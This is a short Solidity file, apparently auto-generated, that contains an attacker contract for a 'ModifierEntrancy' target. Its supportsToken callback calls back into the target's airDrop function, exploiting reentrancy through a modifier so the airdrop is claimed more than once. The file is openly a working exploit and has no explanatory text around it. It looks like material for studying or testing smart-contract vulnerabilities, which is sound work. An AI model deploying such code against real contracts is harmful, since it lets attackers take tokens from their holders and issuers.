// SPDX-License-Identifier: MIT
// Auto-generated Attacker for ModifierEntrancy
// Pattern: modifier
pragma solidity ^0.8.20;

interface IModifierEntrancy {
    function airDrop() external;
    function tokenBalance(address account) external view returns (uint256);
}

contract ModifierEntrancy_Attacker {
    IModifierEntrancy public target;
    bool private reentered;

    constructor(address _target) {
        target = IModifierEntrancy(_target);
    }

    /// @notice supportsToken modifier から呼ばれるコールバック — 再入ベクトル
    function supportsToken() external returns (bytes32) {
        if (!reentered) {
            reentered = true;
            target.airDrop();
        }
        return keccak256(abi.encodePacked("Nu Token"));
    }

    function attack() external {
        reentered = false;
        target.airDrop();
    }

    receive() external payable {}
}
